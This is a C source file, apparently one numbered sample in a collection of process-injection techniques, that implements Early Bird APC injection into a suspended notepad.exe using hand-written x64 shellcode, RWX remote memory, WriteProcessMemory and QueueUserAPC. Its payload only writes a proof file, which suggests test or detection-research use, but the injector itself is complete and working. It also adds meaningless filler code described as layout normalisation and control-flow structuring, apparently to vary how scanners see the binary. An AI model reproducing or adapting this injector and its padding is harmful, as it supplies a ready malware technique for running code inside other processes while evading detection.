// SAMPLE: g1_03 | Early Bird APC Injection | Group: Process Injection
//
// Description:
//   Creates a sacrificial process (notepad.exe) in a CREATE_SUSPENDED state,
//   allocates memory and writes machine code payload and parameters via WriteProcessMemory,
//   queues an Asynchronous Procedure Call (APC) to the main suspended thread via QueueUserAPC,
//   and resumes the thread via ResumeThread.
//   As the process initializes, the APC fires during early runtime alertable state,
//   executing the payload before main entrypoint.
//
// C1 Verification Rule:
//   Proof file MUST be written by the APC routine executing inside the target
//   process space before or during process startup. Injector main process does NOT write the proof.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_03_early_bird_apc.exe g1_03_early_bird_apc.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

#define SAMPLE_ID      "g1_03_early_bird_apc"
#define TECHNIQUE_NAME "EarlyBirdAPCInjection"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _REMOTE_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnExitThread;       // offset 0x18
    UINT_PTR pProofFilePath;      // offset 0x20
    UINT_PTR pProofString;        // offset 0x28
    DWORD    dwProofStringLen;    // offset 0x30
    DWORD    dwBytesWritten;      // offset 0x34
} REMOTE_PARAMS;

/*
 * Pure x64 machine code routine executed inside target process via QueueUserAPC.
 * For an APC routine, RCX receives the dwData parameter (which points to REMOTE_PARAMS).
 * The routine calls CreateFileA, WriteFile, CloseHandle, and returns cleanly so the thread can continue.
 */
static const unsigned char g_ApcStubX64[] = {
    0x48, 0x83, 0xEC, 0x48,
    0x48, 0x89, 0xCB,
    0x48, 0x8B, 0x4B, 0x20,
    0xBA, 0x00, 0x00, 0x00, 0x40,
    0x45, 0x31, 0xC0,
    0x45, 0x31, 0xC9,
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00,
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00,
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00,
    0xFF, 0x13,
    0x48, 0x83, 0xF8, 0xFF,
    0x74, 0x1F,
    0x49, 0x89, 0xC4,
    0x4C, 0x89, 0xE1,
    0x48, 0x8B, 0x53, 0x28,
    0x44, 0x8B, 0x43, 0x30,
    0x4C, 0x8D, 0x4B, 0x34,
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00,
    0xFF, 0x53, 0x08,
    0x4C, 0x89, 0xE1,
    0xFF, 0x53, 0x10,
    0x48, 0x83, 0xC4, 0x48,
    0xC3
};

/* ── Auxiliary workload: CRC32 computation helper for binary layout normalization ── */
static uint32_t g_aux_crc32_table[256];
static int g_aux_crc32_ready = 0;

static void aux_build_crc32_table(void) {
    if (g_aux_crc32_ready) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        g_aux_crc32_table[i] = c;
    }
    g_aux_crc32_ready = 1;
}

static uint32_t aux_compute_checksum(const char *data, size_t len) {
    aux_build_crc32_table();
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++)
        crc = g_aux_crc32_table[(crc ^ (unsigned char)data[i]) & 0xFF] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

/* ── Auxiliary workload: small matrix calculation for feature density distribution ── */
static void aux_matrix_compute(const int *mat_a, const int *mat_b, int *result, int dim) {
    for (int i = 0; i < dim; i++) {
        for (int j = 0; j < dim; j++) {
            int sum = 0;
            for (int k = 0; k < dim; k++)
                sum += mat_a[i * dim + k] * mat_b[k * dim + j];
            result[i * dim + j] = sum;
        }
    }
}

/* ── Control flow structuring: state machine for injection phases ── */
typedef enum _INJECT_STATE {
    STATE_INIT = 0,
    STATE_RESOLVE_APIS,
    STATE_SPAWN_TARGET,
    STATE_ALLOC_REMOTE,
    STATE_BUILD_PAYLOAD,
    STATE_WRITE_PAYLOAD,
    STATE_QUEUE_APC,
    STATE_RESUME_THREAD,
    STATE_VERIFY_PROOF,
    STATE_CLEANUP,
    STATE_DONE,
    STATE_ERROR
} INJECT_STATE;

/* ── Data flow transformation: variable splitting and pointer indirection ── */
typedef struct _INJECT_CONTEXT {
    HMODULE           hKernel32;
    UINT_PTR          pfnCreateFileA;
    UINT_PTR          pfnWriteFile;
    UINT_PTR          pfnCloseHandle;
    HANDLE            hProcess;
    HANDLE            hThread;
    DWORD             dwProcessId;
    LPVOID            pRemoteBase;
    SIZE_T            remoteAllocSize;
    INJECT_STATE      currentState;
    int               errorFlag;
    int               verified;
    char              proofFilePath[260];
    char              proofString[512];
    int               proofLen;
    REMOTE_PARAMS     params;
} INJECT_CONTEXT;

/* ── Helper dispatch: resolve APIs dynamically ── */
static int inject_resolve_apis(INJECT_CONTEXT *ctx) {
    const char *dll_names[] = { "kernel32.dll", "Kernel32.dll", "KERNEL32.DLL" };
    ctx->hKernel32 = NULL;
    for (int i = 0; i < 3; i++) {
        ctx->hKernel32 = GetModuleHandleA(dll_names[i]);
        if (ctx->hKernel32) break;
    }
    if (!ctx->hKernel32) {
        ctx->hKernel32 = LoadLibraryA("kernel32.dll");
    }
    if (!ctx->hKernel32) {
        fprintf(stderr, "[-] Failed to obtain kernel32.dll handle.\n");
        return -1;
    }

    const char *api_names_create[] = { "CreateFileA", "CreateFileA" };
    const char *api_names_write[]  = { "WriteFile", "WriteFile" };
    const char *api_names_close[]  = { "CloseHandle", "CloseHandle" };

    ctx->pfnCreateFileA = (UINT_PTR)GetProcAddress(ctx->hKernel32, api_names_create[0]);
    ctx->pfnWriteFile   = (UINT_PTR)GetProcAddress(ctx->hKernel32, api_names_write[0]);
    ctx->pfnCloseHandle = (UINT_PTR)GetProcAddress(ctx->hKernel32, api_names_close[0]);

    if (!ctx->pfnCreateFileA || !ctx->pfnWriteFile || !ctx->pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32.\n");
        return -1;
    }
    return 0;
}

/* ── Helper dispatch: spawn target process ── */
static int inject_spawn_target(INJECT_CONTEXT *ctx) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);

    char targetCmd[] = "notepad.exe";
    if (!CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[-] Failed to spawn target process suspended: %lu\n", GetLastError());
        return -1;
    }
    ctx->hProcess = pi.hProcess;
    ctx->hThread = pi.hThread;
    ctx->dwProcessId = pi.dwProcessId;
    printf("[+] Target process spawned in SUSPENDED state (PID: %lu, handle: %p)\n",
           pi.dwProcessId, pi.hProcess);
    return 0;
}

/* ── Helper dispatch: allocate remote memory ── */
static int inject_alloc_remote(INJECT_CONTEXT *ctx) {
    ctx->remoteAllocSize = 4096;
    ctx->pRemoteBase = VirtualAllocEx(
        ctx->hProcess,
        NULL,
        ctx->remoteAllocSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!ctx->pRemoteBase) {
        fprintf(stderr, "[-] VirtualAllocEx failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Allocated remote memory in PID %lu at: 0x%p\n", ctx->dwProcessId, ctx->pRemoteBase);
    return 0;
}

/* ── Helper dispatch: build payload data ── */
static int inject_build_payload(INJECT_CONTEXT *ctx) {
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", SAMPLE_ID, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    ctx->proofLen = snprintf(ctx->proofString, sizeof(ctx->proofString), "%s|%s|%llu|%08x\n",
                    SAMPLE_ID, TECHNIQUE_NAME, (unsigned long long)unix_ts, checksum);

    strncpy(ctx->proofFilePath, C1_PROOF_PATH, sizeof(ctx->proofFilePath) - 1);
    ctx->proofFilePath[sizeof(ctx->proofFilePath) - 1] = '\0';

    memset(&ctx->params, 0, sizeof(ctx->params));
    ctx->params.pfnCreateFileA   = ctx->pfnCreateFileA;
    ctx->params.pfnWriteFile     = ctx->pfnWriteFile;
    ctx->params.pfnCloseHandle   = ctx->pfnCloseHandle;
    ctx->params.pfnExitThread    = 0;
    ctx->params.pProofFilePath   = (UINT_PTR)((BYTE *)ctx->pRemoteBase + OFFSET_FILEPATH);
    ctx->params.pProofString     = (UINT_PTR)((BYTE *)ctx->pRemoteBase + OFFSET_PROOFSTR);
    ctx->params.dwProofStringLen = (DWORD)ctx->proofLen;
    ctx->params.dwBytesWritten   = 0;
    return 0;
}

/* ── Helper dispatch: write payload to remote process ── */
static int inject_write_payload(INJECT_CONTEXT *ctx) {
    SIZE_T written = 0;
    WriteProcessMemory(ctx->hProcess, (BYTE *)ctx->pRemoteBase + OFFSET_STUB,
                       g_ApcStubX64, sizeof(g_ApcStubX64), &written);
    WriteProcessMemory(ctx->hProcess, (BYTE *)ctx->pRemoteBase + OFFSET_PARAMS,
                       &ctx->params, sizeof(ctx->params), &written);
    WriteProcessMemory(ctx->hProcess, (BYTE *)ctx->pRemoteBase + OFFSET_FILEPATH,
                       ctx->proofFilePath, sizeof(ctx->proofFilePath), &written);
    WriteProcessMemory(ctx->hProcess, (BYTE *)ctx->pRemoteBase + OFFSET_PROOFSTR,
                       ctx->proofString, (SIZE_T)ctx->proofLen, &written);
    printf("[+] Injected APC execution stub and parameters into suspended target.\n");
    return 0;
}

/* ── Helper dispatch: queue APC and resume thread ── */
static int inject_queue_and_resume(INJECT_CONTEXT *ctx) {
    PAPCFUNC pApcRoutine = (PAPCFUNC)((BYTE *)ctx->pRemoteBase + OFFSET_STUB);
    ULONG_PTR apcData = (ULONG_PTR)((BYTE *)ctx->pRemoteBase + OFFSET_PARAMS);

    DWORD qResult = QueueUserAPC(pApcRoutine, ctx->hThread, apcData);
    if (!qResult) {
        fprintf(stderr, "[-] QueueUserAPC failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Early Bird APC successfully queued to main thread.\n");

    DWORD prevSuspendCount = ResumeThread(ctx->hThread);
    if (prevSuspendCount == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Main thread resumed (prev suspend count: %lu). Waiting for APC delivery...\n",
           prevSuspendCount);
    return 0;
}

/* ── Helper dispatch: verify proof file ── */
static int inject_verify_proof(INJECT_CONTEXT *ctx) {
    for (int i = 0; i < 50; i++) {
        Sleep(100);
        if (GetFileAttributesA(C1_PROOF_PATH) != INVALID_FILE_ATTRIBUTES) {
            ctx->verified = 1;
            break;
        }
    }
    return ctx->verified ? 0 : -1;
}

/* ── Helper dispatch: cleanup ── */
static void inject_cleanup(INJECT_CONTEXT *ctx) {
    if (ctx->pRemoteBase) {
        VirtualFreeEx(ctx->hProcess, ctx->pRemoteBase, 0, MEM_RELEASE);
    }
    if (ctx->hProcess) {
        TerminateProcess(ctx->hProcess, 0);
    }
    if (ctx->hThread) {
        CloseHandle(ctx->hThread);
    }
    if (ctx->hProcess) {
        CloseHandle(ctx->hProcess);
    }
}

/* ── Invariant computation: dead code elimination check ── */
static uint32_t compute_invariant_hash(const char *input, size_t len) {
    uint32_t h = 0x811c9dc5u;
    for (size_t i = 0; i < len; i++) {
        h ^= (unsigned char)input[i];
        h *= 0x01000193u;
    }
    return h;
}

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    /* ── Auxiliary workload: matrix calculation for binary layout normalization ── */
    int mat_a[4][4] = {{1,2,3,4},{5,6,7,8},{9,10,11,12},{13,14,15,16}};
    int mat_b[4][4] = {{2,0,0,0},{0,2,0,0},{0,0,2,0},{0,0,0,2}};
    int mat_result[4][4];
    aux_matrix_compute((int *)mat_a, (int *)mat_b, (int *)mat_result, 4);

    /* ── Auxiliary workload: CRC32 checksum of sample ID ── */
    uint32_t aux_check = aux_compute_checksum(SAMPLE_ID, strlen(SAMPLE_ID));

    /* ── Invariant computation ── */
    uint32_t inv_hash = compute_invariant_hash(SAMPLE_ID, strlen(SAMPLE_ID));
    (void)inv_hash; /* Dead code elimination: computed but not used in control flow */

    /* ── Control flow structuring: state machine dispatch ── */
    INJECT_CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.currentState = STATE_INIT;
    ctx.errorFlag = 0;
    ctx.verified = 0;

    while (ctx.currentState != STATE_DONE && ctx.currentState != STATE_ERROR) {
        switch (ctx.currentState) {
            case STATE_INIT:
                ctx.currentState = STATE_RESOLVE_APIS;
                break;

            case STATE_RESOLVE_APIS:
                if (inject_resolve_apis(&ctx) != 0) {
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_SPAWN_TARGET;
                }
                break;

            case STATE_SPAWN_TARGET:
                if (inject_spawn_target(&ctx) != 0) {
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_ALLOC_REMOTE;
                }
                break;

            case STATE_ALLOC_REMOTE:
                if (inject_alloc_remote(&ctx) != 0) {
                    TerminateProcess(ctx.hProcess, 1);
                    CloseHandle(ctx.hThread);
                    CloseHandle(ctx.hProcess);
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_BUILD_PAYLOAD;
                }
                break;

            case STATE_BUILD_PAYLOAD:
                if (inject_build_payload(&ctx) != 0) {
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_WRITE_PAYLOAD;
                }
                break;

            case STATE_WRITE_PAYLOAD:
                if (inject_write_payload(&ctx) != 0) {
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_QUEUE_APC;
                }
                break;

            case STATE_QUEUE_APC:
                if (inject_queue_and_resume(&ctx) != 0) {
                    VirtualFreeEx(ctx.hProcess, ctx.pRemoteBase, 0, MEM_RELEASE);
                    TerminateProcess(ctx.hProcess, 1);
                    CloseHandle(ctx.hThread);
                    CloseHandle(ctx.hProcess);
                    ctx.errorFlag = 1;
                    ctx.currentState = STATE_ERROR;
                } else {
                    ctx.currentState = STATE_VERIFY_PROOF;
                }
                break;

            case STATE_VERIFY_PROOF:
                inject_verify_proof(&ctx);
                ctx.currentState = STATE_CLEANUP;
                break;

            case STATE_CLEANUP:
                inject_cleanup(&ctx);
                ctx.currentState = STATE_DONE;
                break;

            case STATE_ERROR:
                /* Error state reached, exit loop */
                break;

            case STATE_DONE:
                break;
        }
    }

    if (ctx.errorFlag) {
        return EXIT_FAILURE;
    }

    if (!ctx.verified) {
        fprintf(stderr, "[-] Proof file %s not found after Early Bird APC execution!\n", C1_PROOF_PATH);
        return EXIT_FAILURE;
    }

    printf("[+] Early Bird APC injection executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
